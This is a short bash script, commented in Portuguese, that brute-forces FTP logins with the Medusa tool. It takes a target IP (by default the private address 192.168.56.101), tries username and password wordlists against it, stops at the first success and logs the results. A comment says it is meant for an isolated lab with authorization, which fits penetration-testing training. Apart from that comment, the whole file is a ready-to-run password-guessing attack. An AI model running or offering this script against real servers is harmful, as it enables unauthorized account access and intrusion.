#!/usr/bin/env bash
# Força bruta em FTP com Medusa (laboratório isolado — uso autorizado)
# Uso: ./brute_ftp.sh <IP_DO_ALVO>
set -euo pipefail

ALVO="${1:-192.168.56.101}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"

medusa -h "${ALVO}" \
       -U "${DIR}/wordlists/usuarios.txt" \
       -P "${DIR}/wordlists/senhas.txt" \
       -M ftp -t 4 -f -O "${DIR}/resultados_ftp.log"

echo "[*] Concluido. Veja resultados_ftp.log (procure por [SUCCESS])."
